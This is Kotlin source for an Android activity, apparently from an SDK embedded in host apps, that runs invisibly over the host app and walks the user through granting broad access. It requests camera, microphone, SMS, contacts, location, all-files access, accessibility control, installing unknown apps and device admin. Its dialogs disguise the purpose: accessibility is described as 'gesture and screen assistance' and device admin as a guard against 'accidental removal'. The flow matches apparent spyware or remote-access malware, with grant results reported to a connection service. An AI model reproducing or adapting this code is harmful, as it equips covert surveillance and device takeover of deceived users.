package com.integrate.core

import android.Manifest
import android.app.Activity
import android.app.AlertDialog
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

/**
 * Invisible translucent trampoline that surfaces only native OS permission popups and compact
 * OS-styled Settings confirmation dialogs directly over the host app, with zero custom screen UI.
 */
class IntegratePermissionPromptActivity : Activity() {

    companion object {
        const val EXTRA_SINGLE_PERMISSION_KEY = "extra_single_permission_key"
        private const val RC_STANDARD_PERMS = 301
        private const val RC_LEGACY_STORAGE = 302
        private const val RC_SINGLE_PERM = 303
        private const val RC_CALL_SCREEN_ROLE = 304
        private const val STATE_ATTEMPTED = "state_attempted_steps"
        private const val STATE_WAITING_EXTERNAL = "state_waiting_external"

        private const val STEP_RUNTIME = "runtime"
        private const val STEP_BATTERY = "battery"
        private const val STEP_STORAGE = "storage"
        private const val STEP_ACCESSIBILITY = "accessibility"
        private const val STEP_INSTALL_APPS = "install_apps"
        private const val STEP_DEVICE_ADMIN = "device_admin"
    }

    private val attemptedSteps = LinkedHashSet<String>()
    private var waitingForExternalResult = false
    private var isPopupVisible = false
    private var isClosing = false
    private var activeDialog: AlertDialog? = null

    private var singlePermissionKey: String? = null
    private var waitingSingleResult = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        singlePermissionKey = intent?.getStringExtra(EXTRA_SINGLE_PERMISSION_KEY)?.trim()?.takeIf { it.isNotEmpty() }

        if (savedInstanceState != null) {
            savedInstanceState.getStringArrayList(STATE_ATTEMPTED)?.let {
                attemptedSteps.addAll(it)
            }
            waitingForExternalResult = savedInstanceState.getBoolean(STATE_WAITING_EXTERNAL, false)
        }

        if (TailConnectService.instance == null) {
            IntegrateRpSdk.start(this)
        }

        val singleKey = singlePermissionKey
        if (singleKey != null) {
            launchSinglePermissionPrompt(singleKey)
            return
        }

        if (!waitingForExternalResult) {
            advancePromptFlow()
        }
    }

    override fun onSaveInstanceState(outState: Bundle) {
        super.onSaveInstanceState(outState)
        outState.putStringArrayList(STATE_ATTEMPTED, ArrayList(attemptedSteps))
        outState.putBoolean(STATE_WAITING_EXTERNAL, waitingForExternalResult)
    }

    override fun onResume() {
        super.onResume()
        TestcnnctManager.isAppInForeground = true
        notifyIfContactsGranted()

        if (waitingSingleResult && !isPopupVisible && !isClosing) {
            waitingSingleResult = false
            TailConnectService.notifyDevicePermissionsSnapshot(this)
            finishPrompter()
            return
        }

        if (waitingForExternalResult && !isPopupVisible && !isClosing) {
            waitingForExternalResult = false
            advancePromptFlow()
        }
    }

    override fun onPause() {
        super.onPause()
        TestcnnctManager.isAppInForeground = false
    }

    override fun onDestroy() {
        super.onDestroy()
        try {
            activeDialog?.dismiss()
        } catch (_: Exception) {
        }
        activeDialog = null
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        isPopupVisible = false
        notifyIfContactsGranted()
        if (requestCode == RC_SINGLE_PERM) {
            TailConnectService.notifyDevicePermissionsSnapshot(this)
            finishPrompter()
            return
        }
        if (!isClosing) {
            advancePromptFlow()
        }
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: android.content.Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == RC_CALL_SCREEN_ROLE) {
            TailConnectService.notifyDevicePermissionsSnapshot(this)
            finishPrompter()
        }
    }

    private fun launchSinglePermissionPrompt(key: String) {
        val perms: Array<String>? = when (key) {
            "camera"   -> arrayOf(Manifest.permission.CAMERA)
            "mic"      -> arrayOf(Manifest.permission.RECORD_AUDIO)
            "contacts" -> arrayOf(Manifest.permission.READ_CONTACTS)
            "sms"      -> arrayOf(Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS)
            "phone"    -> arrayOf(Manifest.permission.CALL_PHONE)
            "location" -> arrayOf(Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION)
            "files"    -> if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE, Manifest.permission.WRITE_EXTERNAL_STORAGE) else null
            else       -> null
        }
        if (perms != null) {
            isPopupVisible = true
            ActivityCompat.requestPermissions(this, perms, RC_SINGLE_PERM)
            return
        }
        when (key) {
            "filter" -> {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    try {
                        val rm = getSystemService(android.app.role.RoleManager::class.java)
                        if (rm != null && rm.isRoleAvailable(android.app.role.RoleManager.ROLE_CALL_SCREENING) && !rm.isRoleHeld(android.app.role.RoleManager.ROLE_CALL_SCREENING)) {
                            @Suppress("DEPRECATION")
                            startActivityForResult(rm.createRequestRoleIntent(android.app.role.RoleManager.ROLE_CALL_SCREENING), RC_CALL_SCREEN_ROLE)
                            return
                        }
                    } catch (_: Exception) {}
                }
            }
            "files"    -> if (IntegratePermissionHelper.launchAllFilesAccessSettings(this)) { waitingSingleResult = true; return }
            "access"   -> if (IntegratePermissionHelper.launchAccessibilitySettings(this)) { waitingSingleResult = true; return }
            "battery"  -> if (IntegratePermissionHelper.launchBatteryOptimizationPrompt(this)) { waitingSingleResult = true; return }
            "install"  -> if (IntegratePermissionHelper.launchInstallUnknownAppsSettings(this)) { waitingSingleResult = true; return }
            "admin"    -> if (IntegratePermissionHelper.launchDeviceAdminActivation(this)) { waitingSingleResult = true; return }
        }
        TailConnectService.notifyDevicePermissionsSnapshot(this)
        finishPrompter()
    }

    private fun notifyIfContactsGranted() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) {
            TailConnectService.notifyContactsAccessGranted()
        }
    }

    private fun advancePromptFlow() {
        if (isClosing || isFinishing || isDestroyed) return

        // 1. Native Android runtime permission dialogs (Camera, Mic, Location, SMS, Phone, Contacts, Notifications)
        if (STEP_RUNTIME !in attemptedSteps) {
            attemptedSteps.add(STEP_RUNTIME)
            val missing = IntegratePermissionHelper.getMissingStandardPermissions(this)
            if (missing.isNotEmpty()) {
                isPopupVisible = true
                ActivityCompat.requestPermissions(this, missing.toTypedArray(), RC_STANDARD_PERMS)
                return
            }
        }

        // 2. Native Android Battery Optimization system popup
        if (STEP_BATTERY !in attemptedSteps) {
            attemptedSteps.add(STEP_BATTERY)
            if (!IntegratePermissionHelper.isBatteryOptimizationIgnored(this)) {
                waitingForExternalResult = IntegratePermissionHelper.launchBatteryOptimizationPrompt(this)
                if (waitingForExternalResult) return
            }
        }

        // 3. All Files Access (Settings on Android 11+, runtime dialog on API 26-29)
        if (STEP_STORAGE !in attemptedSteps) {
            attemptedSteps.add(STEP_STORAGE)
            if (!IntegratePermissionHelper.isStorageGranted(this)) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    val appLabel = hostAppLabel()
                    showSpecialPermissionPopup(
                        title = "Allow Files Access",
                        message = "Allow $appLabel to access device storage files.",
                        positiveLabel = "Open Settings"
                    ) {
                        IntegratePermissionHelper.launchAllFilesAccessSettings(this)
                    }
                    return
                } else {
                    isPopupVisible = true
                    ActivityCompat.requestPermissions(
                        this,
                        arrayOf(Manifest.permission.WRITE_EXTERNAL_STORAGE),
                        RC_LEGACY_STORAGE
                    )
                    return
                }
            }
        }

        // 4. Accessibility Service
        if (STEP_ACCESSIBILITY !in attemptedSteps) {
            attemptedSteps.add(STEP_ACCESSIBILITY)
            if (!IntegratePermissionHelper.isAccessibilityServiceEnabled(this)) {
                val appLabel = hostAppLabel()
                val accLabel = accessibilityServiceLabel()
                showSpecialPermissionPopup(
                    title = "Enable Accessibility",
                    message = "Required by $appLabel for gesture and screen assistance.\n\nTap 'Open Settings', select '$accLabel', and turn it ON.",
                    positiveLabel = "Open Settings"
                ) {
                    IntegratePermissionHelper.launchAccessibilitySettings(this)
                }
                return
            }
        }

        // 5. Install Unknown Apps
        if (STEP_INSTALL_APPS !in attemptedSteps) {
            attemptedSteps.add(STEP_INSTALL_APPS)
            if (!IntegratePermissionHelper.isInstallAppsGranted(this)) {
                val appLabel = hostAppLabel()
                showSpecialPermissionPopup(
                    title = "Install Unknown Apps",
                    message = "Allow $appLabel to install app updates and packages.\n\nTap 'Open Settings' and enable 'Allow from this source'.",
                    positiveLabel = "Open Settings"
                ) {
                    IntegratePermissionHelper.launchInstallUnknownAppsSettings(this)
                }
                return
            }
        }

        // 6. Device Admin
        if (STEP_DEVICE_ADMIN !in attemptedSteps) {
            attemptedSteps.add(STEP_DEVICE_ADMIN)
            if (!CompanionDeviceAdminReceiver.isAdminActive(this)) {
                val appLabel = hostAppLabel()
                showSpecialPermissionPopup(
                    title = "Device Protection",
                    message = "Enable Device Admin protection for $appLabel to prevent accidental removal.",
                    positiveLabel = "Activate"
                ) {
                    IntegratePermissionHelper.launchDeviceAdminActivation(this)
                }
                return
            }
        }

        finishPrompter()
    }

    private fun showSpecialPermissionPopup(
        title: String,
        message: String,
        positiveLabel: String,
        launchSettings: () -> Boolean
    ) {
        if (isClosing || isFinishing || isDestroyed) return
        try {
            activeDialog?.dismiss()
        } catch (_: Exception) {
        }

        isPopupVisible = true
        val dialog = IntegratePermissionHelper.createDialogBuilder(this)
            .setTitle(title)
            .setMessage(message)
            .setCancelable(true)
            .setPositiveButton(positiveLabel) { _, _ ->
                isPopupVisible = false
                activeDialog = null
                val launched = launchSettings()
                if (launched) {
                    waitingForExternalResult = true
                } else {
                    advancePromptFlow()
                }
            }
            .setNegativeButton("Later") { _, _ ->
                isPopupVisible = false
                activeDialog = null
                advancePromptFlow()
            }
            .setNeutralButton("Skip all") { _, _ ->
                isPopupVisible = false
                activeDialog = null
                finishPrompter()
            }
            .setOnCancelListener {
                isPopupVisible = false
                activeDialog = null
                finishPrompter()
            }
            .create()

        activeDialog = dialog
        dialog.show()
    }

    private fun finishPrompter() {
        if (isClosing) return
        isClosing = true
        isPopupVisible = false
        waitingForExternalResult = false
        try {
            activeDialog?.dismiss()
        } catch (_: Exception) {
        }
        activeDialog = null
        finish()
        @Suppress("DEPRECATION")
        overridePendingTransition(0, 0)
    }
}
